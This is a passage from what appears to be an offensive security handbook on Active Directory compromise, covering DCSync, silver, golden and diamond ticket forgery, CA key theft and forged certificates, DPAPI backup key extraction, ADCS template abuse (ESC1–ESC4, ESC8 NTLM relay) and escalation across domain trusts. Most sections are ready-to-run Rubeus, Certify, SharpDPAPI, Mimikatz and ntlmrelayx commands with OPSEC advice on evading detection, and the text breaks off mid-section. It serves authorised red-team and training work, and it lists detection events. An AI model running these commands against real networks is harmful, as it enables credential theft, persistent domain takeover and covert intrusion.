- SweetPotato creates a named pipe and triggers SYSTEM authentication — generates Windows Security event 4624 (logon type 9).
- Dropping an executable to disk risks AV/EDR detection — consider writable directories that are excluded from scanning.
- The `PrintSpoofer` technique (default in SweetPotato) may be patched on fully updated servers — test before relying on it.


## 16. Domain Dominance


Once domain admin privileges are obtained, an adversary extracts high-value authentication material to maintain that level of access almost indefinitely. This chapter covers DCSync, ticket forgery (silver, golden, and diamond tickets), forged certificates, and DPAPI backup key extraction.


### 16.1 DCSync


Domain controllers replicate data between themselves using the **Directory Replication Service (DRS)** protocol. DCSync (**T1003.006**) abuses this protocol to pull usernames and password hashes directly from a DC, requiring domain admin, enterprise admin, or DC computer account access.


The primary target is the `krbtgt` account. Its secret encrypts and signs all TGTs, so possessing this hash enables forging valid TGTs for any domain user. Unlike computer account passwords, the `krbtgt` password is never automatically rotated by Active Directory.


#### Methodology


- [ ] Extract the krbtgt hash via DCSync

```powershell
dcsync [domain] [DOMAIN]\krbtgt
```

- [ ] Extract a specific user account hash

```powershell
dcsync [domain] [DOMAIN]\[user]
```


#### 16.1.1 Detection


DRS traffic is legitimate between domain controllers, so its presence alone is not an indicator. Defenders must look for replication requests originating from non-DC IP addresses.


| Event ID | GUID | Description |
| --- | --- | --- |
| 4662 | `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` | DS-Replication-Get-Changes / Get-Changes-All |
| 4662 | `89e95b76-444d-4c62-991a-0facbeda640c` | DS-Replication-Get-Changes-In-Filtered-Set |


#### OPSEC


- Replication traffic from a non-DC source is anomalous — only run DCSync from hosts that blend with normal replication patterns, or accept the detection risk.
- Event 4662 with the replication GUIDs logged when Directory Service Access auditing is enabled — monitor for these when validating blue team coverage.


### 16.2 Silver Tickets


A **silver ticket** (**T1558.002**) is a forged Kerberos service ticket signed with a service's secret (the computer account hash). It grants access to a specific service on a specific machine without contacting the KDC. Computer account passwords rotate every 30 days by default, limiting the persistence window.


| Rubeus Parameter | Purpose |
| --- | --- |
| `/service` | Target SPN (e.g., `cifs/host`, `MSSQLSvc/host:1433`) |
| `/aes256` or `/rc4` | Service account hash |
| `/user` | Username to impersonate |
| `/domain` | FQDN of the target domain |
| `/sid` | Domain SID |
| `/id` | RID of the impersonated user (default: 500) |
| `/groups` | Group RIDs to embed (default: 520,512,513,519,518) |
| `/nowrap` | Output ticket on a single line for easy copy |


#### Methodology


- [ ] Forge a CIFS silver ticket using the target computer's AES256 hash

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe silver /service:cifs/[sql-target] /aes256:[aes256-key] /user:[user] /domain:[DOMAIN] /sid:[domain-SID] /nowrap
```

- [ ] Create a sacrificial logon session and import the ticket: Pass the ticket into the session

```powershell
make_token [DOMAIN]\[user] [password]
```


```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe ptt /ticket:doIFb[...snip...]kYi0x
```



   Verify access to the target:
    ```powershell
ls \\[sql-target]\c$
```

   Revert the token when finished:
    ```powershell
rev2self
```



#### 16.2.1 Silver Tickets for MSSQL


When a Kerberoasted service account password is recovered, the hash can forge a service ticket impersonating a known sysadmin user against the MSSQL service, even if the service account itself lacks sysadmin privileges.


- [ ] Convert the plaintext password to hash equivalents

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe hash /user:[svc-account] /domain:[DOMAIN] /password:[password]
```

- [ ] Forge a silver ticket for the MSSQLSvc SPN with custom RID and groups

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe silver /service:MSSQLSvc/[sql-target]:1433 /rc4:FC525C9683E8FE067095BA2DDC971889 /user:[user] /id:1108 /groups:513,1106,1107,4602 /domain:[DOMAIN] /sid:[domain-SID] /nowrap
```

- [ ] Import the ticket and verify MSSQL access: Query the database instance

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe ptt /ticket:doIFV[...snip...]xNDMz
```


```powershell
execute-assembly C:\Tools\SQLRecon\SQLRecon\SQLRecon\bin\Release\SQLRecon.exe /a:wintoken /h:[sql-target] /m:info
```





#### OPSEC


- PAC validation — when enabled on the target computer, the service validates the PAC signature with the KDC; since a silver ticket is signed with the computer hash (not the krbtgt hash), validation fails and access is denied.
- Missing 4769 event — legitimate service ticket use produces a 4769 (TGS-REQ) on the DC before a 4624 on the target; a silver ticket produces a 4624 with no corresponding 4769.
- Anomalous ticket data — realm name in lowercase, unusual lifetime values, or incorrect group memberships can flag a forged ticket.


### 16.3 Golden Tickets


A **golden ticket** (**T1558.001**) is a forged TGT signed with the `krbtgt` AES256 hash. Unlike a silver ticket, it grants access to any service on any machine in the domain as any user. The `krbtgt` hash is never rotated automatically, making this the single most powerful persistence secret in Active Directory.


#### Methodology


- [ ] Obtain the krbtgt AES256 hash via DCSync (see section 16.1).
- [ ] Forge a golden ticket offline

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe golden /aes256:[aes256-key] /user:[user] /domain:[DOMAIN] /sid:[domain-SID] /nowrap
```

- [ ] Import the TGT and access a target service: Steal the token and verify access

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:[user] /password:[password] /ticket:doIFg[...snip...]uQ09N
```


```powershell
steal_token <PID>
ls \\[dc]\c$
```





#### OPSEC


- Missing AS-REQ — a golden ticket produces TGS-REQs (event 4769) without a preceding AS-REQ (event 4768) for the impersonated user.
- Anomalous ticket lifetime — Mimikatz sets forged ticket lifetimes to 10 years by default; the standard domain policy is 10 hours with 7-day renewal. Rubeus handles this better but always verify.
- The `krbtgt` password should be rotated twice (to invalidate cached tickets) as part of breach remediation.


### 16.4 Diamond Tickets


A **diamond ticket** starts with a legitimate TGT obtained from the KDC, then decrypts it with the `krbtgt` hash, modifies internal fields (username, RID, groups), and re-encrypts it. The result is functionally identical to a golden ticket but with metadata (timestamps, flags, lifetime) that matches the domain's Kerberos policy, making it harder to detect.


Because the original TGT is requested via a real AS-REQ, there is no gap in the Kerberos event chain that defenders look for with golden tickets.


| Rubeus Parameter | Purpose |
| --- | --- |
| `/tgtdeleg` | Use Kerberos GSS-API delegation trick to get a TGT without credentials |
| `/krbkey` | krbtgt AES256 hash for decryption and re-encryption |
| `/ticketuser` | Username to impersonate in the modified ticket |
| `/ticketuserid` | RID of the impersonated user |
| `/groups` | Group RIDs to embed (default: 520,512,513,519,518) |


#### Methodology


- [ ] Forge a diamond ticket from Beacon using TGT delegation

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe diamond /tgtdeleg /krbkey:[aes256-key] /ticketuser:Administrator /ticketuserid:500 /domain:[DOMAIN] /nowrap
```

- [ ] Verify the modified ticket with Rubeus describe

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe describe /servicekey:[aes256-key] /ticket:doIF5[...snip...]5DT00=
```

- [ ] Import the diamond ticket and use it

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe ptt /ticket:doIF5[...snip...]5DT00=
```


#### OPSEC


- Peripheral metadata matches legitimate tickets — ticket lifetimes, flags, and encryption types all conform to domain policy.
- Some fields (e.g., `FullName`) may still reflect the original user, not the impersonated one — a potential detection point for defenders inspecting PAC contents.
- Requires the `krbtgt` AES256 hash, same as a golden ticket.


### 16.5 Forged Certificates


When AD CS is deployed, the CA private key can sign certificates for any domain principal. Extracting this key from a compromised CA server functions like possessing the `krbtgt` hash: it enables forging certificates that request valid TGTs for any user. The default CA key validity is 5 years, sometimes configured to 10+ years.


CA servers are often not treated with the same sensitivity as domain controllers. Lower-privileged roles like server admins may have local admin access to the CA, making this both a privilege escalation and a persistence path.


#### Methodology


- [ ] From a session on the CA, extract the machine certificate and private key

```powershell
execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe certificates /machine
```

- [ ] Save the output to a `.pem` file and convert to `.pfx`

```bash
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out sub-ca.pfx
```

- [ ] Forge a certificate for the target user (user must exist in AD)

```powershell
C:\Tools\ForgeCert\ForgeCert\bin\Release\ForgeCert.exe --CaCertPath .\sub-ca.pfx --CaCertPassword pass123 --Subject "CN=User" --SubjectAltName "[user]@[domain]" --NewCertPath .\fake.pfx --NewCertPassword pass123
```

- [ ] Base64-encode the forged certificate and request a TGT: Request TGT with the forged certificate

```bash
cat fake.pfx | base64 -w 0
```


```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:[user] /domain:[domain] /enctype:aes256 /certificate:MIACAQ[...snip...]IEAAAA /password:pass123 /nowrap
```





#### OPSEC


- Machine certificates can also be forged — combine with S4U2self to gain access to any machine or service in the domain.
- CA key validity outlasts most other persistence mechanisms — the forged certificate remains valid until the CA key expires or is revoked.
- No officially supported way to rotate the CA private key without rebuilding the PKI hierarchy.


### 16.6 DPAPI Backup Keys


DPAPI encrypts user secrets (Credential Manager, browser passwords) with a **masterkey** derived from the user's password. A backup copy of each masterkey is encrypted with a domain-wide **backup key** stored in Active Directory. This backup key is generated once during domain creation and is never automatically changed. There is no officially supported rotation mechanism.


Extracting the backup key allows decryption of all DPAPI-protected blobs for every user in the domain, regardless of password changes.


#### Methodology


- [ ] Extract the domain DPAPI backup key (requires domain admin)

```powershell
execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe backupkey
```

- [ ] With local admin on a target host, triage credentials for all users (will fail without masterkey cache)

```powershell
execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe credentials
```

- [ ] Decrypt credentials using the domain backup key via `/pvk`

```powershell
execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe credentials /pvk:HvG1s[...snip...]lXQns=
```


#### OPSEC


- The `/rpc` method only works when the current user owns the masterkey — for cross-user decryption, the domain backup key (`/pvk`) is required.
- Backup key extraction uses the BackupKey Remote Protocol (MS-BKRP) — monitor RPC calls to the domain controller on the associated named pipe.
- No rotation mechanism exists — if the backup key is compromised, all historical and future DPAPI secrets remain at risk until AD is rebuilt.


### 16.7 Ticket Forgery Comparison


Each ticket forgery technique has different requirements, scope, and detection profiles. Use this table to select the right approach for the operational scenario.


| Technique | Secret Required | Scope | Lifetime | Detection Difficulty |
| --- | --- | --- | --- | --- |
| Silver Ticket | Computer/service account hash | Single service on single host | ~30 days (computer password rotation) | Missing 4769 event, PAC validation failure |
| Golden Ticket | krbtgt AES256 hash | Any user, any service, any host | Until krbtgt password is rotated twice | Missing 4768 event, anomalous ticket lifetime |
| Diamond Ticket | krbtgt AES256 hash | Any user, any service, any host | Until krbtgt password is rotated twice | PAC field anomalies (e.g., FullName mismatch) |
| Forged Certificate | CA private key | Any user, any service, any host | CA key validity (5-10+ years) | Certificate revocation monitoring, PKI audit logs |


## 17. Active Directory Certificate Services


**Active Directory Certificate Services (ADCS)** is a Windows server role for issuing and managing PKI certificates used for encryption, digital signatures, and authentication. Misconfigurations in ADCS can provide privilege escalation and persistence paths that survive password rotations and are often overlooked by defenders.


### 17.1 ADCS Overview


ADCS integrates with AD DS to issue **X.509 certificates** that bind a public key to a domain principal (user or computer). User authentication via certificates is the primary attack surface covered here, based largely on the 2021 *Certified Pre-Owned* research.


| Certificate Field | Description |
| --- | --- |
| Issuer | Distinguished name of the issuing CA |
| Serial Number | Unique identifier per certificate per CA |
| Validity | Time window during which the certificate is valid |
| Subject | Distinguished name of the certificate holder |
| Subject Alternative Name (SAN) | Alternate names for the subject (UPN, DNS, email) |
| Extended Key Usage (EKU) | OIDs defining permitted certificate purposes |
| Basic Constraints | Whether the cert is issued to a CA, user, computer, or service |
| CRL Distribution Points | URLs where the certificate revocation list is published |


#### 17.1.1 Common EKU OIDs


| EKU | OID |
| --- | --- |
| Client Authentication | `1.3.6.1.5.5.7.3.2` |
| Server Authentication | `1.3.6.1.5.5.7.3.1` |
| Secure Email | `1.3.6.1.5.5.7.3.4` |
| Encrypting File System | `1.3.6.1.4.1.311.10.3.4` |
| Any Purpose | `2.5.29.37.0` |


Certificates with overly permissive EKUs (such as Any Purpose or a blank EKU field) are significantly easier to abuse. Certificates used for privilege escalation must include an EKU that enables client authentication.


### 17.2 Certificate Templates


**Certificate templates** are pre-built rule sets that define what fields, EKUs, and permissions apply to incoming certificate requests. Administrators duplicate and customize them for specific use cases. Several template settings are particularly relevant to attackers.


| Setting | Significance |
| --- | --- |
| ENROLLEE_SUPPLIES_SUBJECT | Requestor provides the Subject/SAN — can impersonate any principal |
| Manager Approval Required | If false, certificates issue immediately without review |
| Authorized Signatures Required | If zero, no co-signing needed for the request |
| Extended Key Usage | Determines what the certificate can be used for |
| Enrollment Permissions (DACL) | Controls which principals can enroll for the template |


Templates where Domain Users can enroll, manager approval is disabled, and the subject is supplied by the requestor are prime escalation targets.


### 17.3 Enumeration


**Certify** is the primary tool for discovering CAs, templates, and associated vulnerabilities. Enumeration should target both the CA configuration and the enabled templates.


#### Methodology


- [ ] Enumerate certificate authorities in the domain

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe enum-cas --quiet
```

- [ ] Find vulnerable enabled templates (filtering out admin-only templates)

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins --quiet
```


The `enum-cas` output reveals the CA name, DNS hostname, certificate chain (useful for identifying subordinate CAs), enrollment permissions, enabled templates, and any CA-level vulnerabilities such as ESC7 or ESC8.


### 17.4 ESC1 — Enrollee Supplies Subject


ESC1 applies when a template allows the requestor to supply the certificate subject (`ENROLLEE_SUPPLIES_SUBJECT` flag), has a client authentication EKU, requires no approval, and grants enrollment rights to low-privileged principals. The attacker requests a certificate with an arbitrary SAN, such as a Domain Admin UPN.


| Prerequisite | Required Value |
| --- | --- |
| `ENROLLEE_SUPPLIES_SUBJECT` | Enabled |
| Manager Approval | False |
| Authorized Signatures | 0 |
| EKU | Client Authentication (or PKINIT, Smart Card Logon, Any Purpose, Sub CA, blank) |
| Enrollment Rights | Domain Users or other low-priv group |


#### Methodology


- [ ] Request a certificate with a target user's UPN as the SAN

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe request --ca "[sccm-server]\[CA-NAME]" --template ESC1 --upn Administrator --quiet
```

- [ ] Use the issued PFX certificate to request a TGT via PKINIT

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:[user] /domain:[DOMAIN] /certificate:MIACAQMwg... /enctype:aes256 /nowrap
```


#### OPSEC


- Certificate requests generate Event ID 4887 on the CA — the SAN field in the event reveals the impersonated identity.
- Always use `/enctype:aes256` with Rubeus to avoid requesting RC4 tickets, which stand out in logs.


### 17.5 ESC2 — Any Purpose / No EKU


ESC2 applies when a template has the **Any Purpose** EKU (`2.5.29.37.0`) or a blank EKU field. The resulting certificate can be used for any purpose without restriction. If `ENROLLEE_SUPPLIES_SUBJECT` is also set, the attack mirrors ESC1. Otherwise, it can be chained with ESC3.


#### Methodology


- [ ] Identify ESC2-vulnerable templates (Any Purpose or blank EKU)

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins --quiet
```

- [ ] If `ENROLLEE_SUPPLIES_SUBJECT` is set, exploit as ESC1. Otherwise, chain with the ESC3 enrollment agent technique.


### 17.6 ESC3 — Certificate Request Agent


ESC3 applies when a template has the **Certificate Request Agent** EKU. Certificates from this template can co-sign enrollment requests on behalf of other users. Exploitation is a two-step process: first obtain an enrollment agent certificate, then use it to request a second certificate (from a template like `User` with Client Authentication EKU) on behalf of a target principal.


#### Methodology


- [ ] Request a Certificate Request Agent certificate

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe request --ca "[sccm-server]\[CA-NAME]" --template ESC3 --quiet
```

- [ ] Use the agent certificate to request a User certificate on behalf of a target

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe request-agent --ca "[sccm-server]\[CA-NAME]" --template User --target [user] --agent-pfx MIACAQ...AAAAA= --quiet
```

- [ ] Use the resulting PFX with Rubeus `asktgt` to obtain a TGT for the target user.


### 17.7 ESC4 — Template ACL Abuse


ESC4 applies when low-privileged principals hold write permissions on a certificate template, allowing them to modify it into a vulnerable state. The template can then be exploited via ESC1 or ESC3 techniques.


| Permission | Effect |
| --- | --- |
| `Owner` | Implicit full control — can edit any template property |
| `FullControl` | Explicit full control — can edit any template property |
| `WriteProperty` | Generic write — can edit any template property |
| `WriteOwner` | Can change the template owner |
| `WriteDacl` | Can modify the template access controls |


#### Methodology


- [ ] Enable the `ENROLLEE_SUPPLIES_SUBJECT` flag on the vulnerable template

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe manage-template --template ESC4 --supply-subject --quiet
```

- [ ] Verify the flag is set

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe enum-templates --template ESC4 --quiet
```

- [ ] Exploit the modified template via the ESC1 technique (request with `--upn`).
- [ ] Revert the template changes after exploitation to reduce forensic footprint.


#### 17.7.1 Additional manage-template Flags


| Flag | Effect |
| --- | --- |
| `--enroll ` | Grant enrollment rights to a principal |
| `--manager-approval` | Toggle manager approval on/off |
| `--authorized-signatures 0` | Set required co-signatures to zero |
| `--client-auth` | Toggle Client Authentication EKU |
| `--pkinit-auth` | Toggle PKINIT Client Authentication EKU |
| `--smartcard-logon` | Toggle Smart Card Logon EKU |
| `--supply-subject` | Toggle `ENROLLEE_SUPPLIES_SUBJECT` flag |


#### OPSEC


- Template modifications generate directory change events — revert changes immediately after obtaining the certificate.
- Modifying a production template can break legitimate enrollment workflows.


### 17.8 ESC8 — NTLM Relay to HTTP Enrollment


CAs with HTTP-based web enrollment (`http://<ca>/certsrv/`) that lack HTTPS with channel binding are vulnerable to NTLM relay. An attacker coerces authentication from a high-value target (typically a domain controller), relays the NTLM handshake to the CA web endpoint, and obtains a certificate for the victim principal.


The relay cannot target the same machine that originated the authentication. The setup requires unbinding port 445 on a compromised host, tunneling traffic through a reverse port forward, and running `ntlmrelayx` on the attacker machine via a SOCKS proxy.


#### Methodology


- [ ] Confirm ESC8 vulnerability on the CA

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe enum-cas --filter-vulnerable --hide-admins --quiet
```

- [ ] Verify port 445 is bound (PID 4 = system)

```powershell
netstat
```

- [ ] Disable `lanmanserver` auto-start and stop the SMB driver stack

```powershell
sc_config lanmanserver "C:\Windows\system32\svchost.exe -k netsvcs -p" 1 4
sc_stop lanmanserver
sc_stop srv2
sc_stop srvnet
```

- [ ] Start a reverse port forward on 445 to the attacker's ntlmrelayx port

```powershell
rportfwd_local 445 localhost 7445
```

- [ ] Start a SOCKS proxy for ntlmrelayx outbound traffic

```powershell
socks 1080 socks5
```

- [ ] Run ntlmrelayx targeting the CA web enrollment endpoint

```bash
proxychains impacket-ntlmrelayx -t http://[ip]/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

- [ ] Coerce authentication from the target (e.g., domain controller) to the compromised host

```powershell
execute-assembly C:\Tools\SharpSystemTriggers\SharpSpoolTrigger\bin\Release\SharpSpoolTrigger.exe [team-server-ip] [ip]
```

- [ ] Use the relayed DC certificate with Rubeus `asktgt`, then perform S4U2self for a usable service ticket.


#### OPSEC


- Unbinding port 445 breaks all SMB services (file shares, SMB Beacons) on the compromised host — avoid doing this on critical servers.
- Re-enable `lanmanserver` and restart the service stack after the attack to restore normal operations.
- If the host is a workstation, a firewall rule allowing inbound 445 may be required.
- The coerced authentication and relay generate events on both the target machine and the CA.


### 17.9 Certificate Persistence


Certificates provide long-lived persistence because they remain valid until expiration or explicit revocation — password changes do not invalidate them. Default User certificates are valid for one year. This technique does not require a vulnerable template.


#### 17.9.1 User Persistence


Issued user certificates reside in the user's Personal Certificate Store. They can be enumerated with Seatbelt and exported with Mimikatz. Alternatively, request a fresh certificate from any template with Client Authentication EKU.


- [ ] Enumerate certificates in the current user's store

```powershell
execute-assembly C:\Tools\Seatbelt\Seatbelt\bin\Release\Seatbelt.exe Certificates
```

- [ ] Export user certificates with Mimikatz

```powershell
mimikatz crypto::certificates /export
```

- [ ] Base64-encode the exported PFX and request a TGT

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:[user] /enctype:aes256 /certificate:MIINeg...IH0A== /password:mimikatz /nowrap
```

- [ ] Or request a new user certificate directly

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe request --ca "[dc]\sub-ca" --template User --quiet
```


#### 17.9.2 Computer Persistence


Computer certificates are stored in the Local Machine certificate store and require elevated privileges to extract. When requesting a new machine certificate with Certify, the `--machine` flag auto-elevates to SYSTEM.


- [ ] Export machine certificates (requires elevation)

```powershell
mimikatz !crypto::certificates /systemstore:local_machine /export
```

- [ ] Request a TGT for the computer account using the exported certificate

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:WKSTN-1$ /enctype:aes256 /certificate:MIINCA...IH0A== /password:mimikatz /nowrap
```

- [ ] Or request a new machine certificate directly

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe request --ca "[dc]\sub-ca" --template Machine --machine --quiet
```


#### OPSEC


- Certificate enrollment generates Event ID 4887 on the CA and Event ID 4886 for certificate issuance.
- Mimikatz `crypto::certificates /export` writes PFX files to disk — download and delete them promptly.
- Use `/enctype:aes256` with Rubeus to avoid default RC4 ticket requests.


### 17.10 DPERSIST1 — Golden Certificates


If an attacker compromises a CA server, they can extract the CA's private key used to sign all issued certificates. With this key, certificates can be forged offline for any domain principal — analogous to forging golden tickets with the `krbtgt` hash. Forged certificates remain valid until their expiration date unless manually revoked.


This technique assumes the CA is a Tier 0 asset (same privilege tier as domain controllers). Compromising it typically requires Domain Admin or equivalent access.


#### Methodology


- [ ] From a Beacon on the CA server, dump the CA certificate and private key

```powershell
execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe manage-self --dump-certs --quiet
```

- [ ] Save the base64 PFX to disk on the attacker machine

```powershell
[IO.File]::WriteAllBytes("C:\Users\[user]\Desktop\[ca-cert].pfx", [Convert]::FromBase64String("MIACAQ...AAAAA="))
```

- [ ] Forge a golden certificate for a target user

```powershell
C:\Tools\Certify\Certify\bin\Release\Certify.exe forge --ca-cert .\Desktop\[ca-cert].pfx --quiet --upn Administrator --subject CN=Administrator,CN=Users,DC=[domain-component],DC=[tld] --sid [domain-SID] --crl "ldap:///CN=[CA-NAME],CN=[sccm-server],CN=CDP,CN=Public Key Services,CN=Services,CN=Configuration,DC=[DOMAIN-COMPONENT],DC=[TLD]"
```

- [ ] Use the forged PFX with Rubeus to obtain a TGT

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:[user] /domain:[DOMAIN] /certificate:MIACAQMwg... /enctype:aes256 /nowrap
```


#### OPSEC


- The stolen CA key provides indefinite persistence — forged certificates are indistinguishable from legitimately issued ones unless the serial number is cross-referenced against CA logs.
- The CA private key is the single most sensitive cryptographic asset in the PKI — protect exfiltrated copies accordingly.
- Longer validity periods on forged certificates extend the persistence window but also increase the risk of detection through certificate audits.


## 18. Forest & Domain Trusts


### 18.1 Trust Fundamentals


Active Directory environments frequently contain trust relationships between forests and domains, allowing resource sharing across administrative boundaries. Understanding trust types, directions, and transitivity is essential for identifying lateral movement paths between domains.


| Trust Type | Direction | Transitivity | Created When |
| --- | --- | --- | --- |
| Parent-Child | Two-way | Transitive | New domain added to existing tree |
| Tree-Root | Two-way | Transitive | New domain tree added to existing forest |
| External | One or two-way | Non-transitive | Manually created between domains in different forests |
| Forest | One or two-way | Transitive | Manually created between different forests |


**Transitivity** determines whether a trust extends beyond the two parties involved. If Domain A trusts Domain B and Domain B trusts Domain C, a transitive trust means Domain A implicitly trusts Domain C. **Direction** controls the flow of access: a one-way trust from A to B allows users in A to access resources in B but not the reverse. Two-way trusts are implemented as two one-way trusts in opposite directions.


The direction of a trust is opposite to the direction of access. An **inbound** trust means principals from the foreign domain can access your resources. An **outbound** trust means your principals can access the foreign domain's resources. The official security boundary in Active Directory exists only at the forest level, not the domain level.


#### 18.1.1 Trusted Domain Objects


Each trust is stored as a **Trusted Domain Object** (TDO) in Active Directory. TDOs contain the trust type, transitivity, direction, and the shared inter-realm key. The PDC in the trusting domain rotates the TDO password every 30 days.


#### Methodology


- [ ] Enumerate TDOs via LDAP

```bash
beacon> ldapsearch (objectClass=trustedDomain)
```


| TDO Attribute | Description |
| --- | --- |
| `name` | FQDN of the trusted/trusting domain |
| `flatName` | NetBIOS name of the domain |
| `trustDirection` | `0` = disabled, `1` = inbound, `2` = outbound, `3` = bidirectional |
| `trustAttributes` | Bitwise flags defining trust properties (see below) |


| trustAttributes Value | Flag | Meaning |
| --- | --- | --- |
| `1` | `TRUST_ATTRIBUTE_NON_TRANSITIVE` | Trust is non-transitive |
| `4` | `TRUST_ATTRIBUTE_QUARANTINED_DOMAIN` | SID filtering enabled |
| `8` | `TRUST_ATTRIBUTE_FOREST_TRANSITIVE` | Transitive forest trust |
| `32` | `TRUST_ATTRIBUTE_WITHIN_FOREST` | Both domains in the same forest |
| `64` | `TRUST_ATTRIBUTE_TREAT_AS_EXTERNAL` | Cross-forest external trust; SID filtering implied |


### 18.2 Inter-Realm Tickets


When a client requests a service ticket for a service in a foreign realm, its own KDC cannot issue that ticket directly because it lacks the foreign service's secret. Instead, the KDC issues an **inter-realm TGT** encrypted with a shared inter-realm key. The client then presents this inter-realm TGT to the foreign KDC, which decrypts it and returns the requested service ticket.


All parent-child trusts within a forest share the same inter-realm key, which is how trust transitivity is implemented. Non-transitive trusts each get a unique inter-realm key. Microsoft refers to the inter-realm TGT as a "TGS referral."


#### 18.2.1 Trust Accounts


When a trust is created, the trusting realm's ticket-granting service is registered as a principal in the trusted realm's KDC, using the flat name of the opposing realm (e.g., `PARTNER$`). The inter-realm key serves as the password for this account. The trusted domain fetches the shared key from this account, while the trusting domain stores it inside the TDO.


#### Methodology


- [ ] Enumerate trust accounts by querying for `SAM_TRUST_ACCOUNT`

```bash
beacon> ldapsearch (samAccountType=805306370) --attributes samAccountName
```


### 18.3 Parent-Child Trusts


Adding a child domain to a forest automatically creates a two-way transitive trust with its parent. Because these trusts are transitive, an implicit trust chain exists from any child domain up to the forest root. An adversary with domain admin privileges in any child domain can escalate to enterprise admin in the forest root.


The attack works by forging a golden or diamond ticket with **SID History** containing the SID of a privileged group (e.g., Enterprise Admins) in the parent domain. SID History was designed for migration scenarios, but it can be abused to inject arbitrary group memberships into a Kerberos ticket.


#### Methodology


- [ ] Confirm the parent-child trust (`trustDirection: 3`, `trustAttributes: 32`)

```bash
beacon> ldapsearch (objectClass=trustedDomain)
```

- [ ] Obtain the parent domain SID

```bash
beacon> ldapsearch (objectClass=domain) --attributes objectSid --hostname [dc] --dn DC=[domain-component],DC=[tld]
```

- [ ] Forge a golden ticket with SID History (offline, requires child krbtgt hash)

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe golden /aes256:<child-krbtgt-aes256> /user:[user] /domain:child.[domain] /sid:<child-domain-SID> /sids:<parent-EA-group-SID>-519 /nowrap
```

- [ ] Or forge a diamond ticket (online, modifies a legitimate TGT)

```bash
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /sids:<parent-EA-group-SID>-519 /krbkey:<child-krbtgt-aes256> /nowrap
```

- [ ] Inject the ticket and access the forest root DC

```bash
beacon> ls \\[dc]\c$
```


| Rubeus Parameter | Description |
| --- | --- |
| `/aes256` | AES256 hash of the child domain's krbtgt |
| `/user` | Username to impersonate |
| `/domain` | FQDN of the child domain |
| `/sid` | SID of the child domain |
| `/sids` | SID(s) to inject into SID History (e.g., Enterprise Admins SID) |
| `/tgtdeleg` | Obtains a usable TGT for the current user (diamond only) |
| `/krbkey` | AES256 hash of the child krbtgt (diamond only) |
| `/ticketuser` | User to impersonate (diamond only) |
| `/ticketuserid` | RID of the impersonated user (diamond only) |


#### OPSEC


- Golden tickets with SID History generate event 4769 with an encryption type that may not match the domain's policy — diamond tickets are harder to detect because they modify a legitimately issued TGT.
- SID History injection is flagged by rules watching for well-known SIDs (e.g., `S-1-5-21-*-519`) appearing in non-EA accounts — consider using less conspicuous group SIDs where possible.


### 18.4 Inbound Trusts


An inbound trust means the foreign domain trusts your domain. Principals in your domain can access resources in the foreign domain by design. The strategy is to identify which local principals have been granted access to the foreign domain and impersonate them. SID History attacks do not work across external/forest trusts because **SID filtering** strips non-native SIDs.


#### Methodology


- [ ] Confirm the inbound trust (`trustDirection: 1`)

```bash
beacon> ldapsearch (objectClass=trustedDomain)
```

- [ ] Enumerate Foreign Security Principals in the trusting domain

```bash
beacon> ldapsearch (objectClass=foreignSecurityPrincipal) --attributes cn,memberOf --hostname [trusted-domain] --dn DC=partner,DC=com
```

- [ ] Ignore default well-known SIDs (`S-1-5-4`, `S-1-5-9`, `S-1-5-11`, `S-1-5-17`). Resolve any remaining SIDs in the local domain

```bash
beacon> ldapsearch (objectSid=S-1-5-21-<domain-SID>-<RID>)
```

- [ ] Enumerate the group's members to find impersonation targets

```powershell
powershell Get-DomainGroupMember -Identity "Partner Jump Users" | select MemberName
```

- [ ] Enumerate machines in the foreign domain for further target scoping

```bash
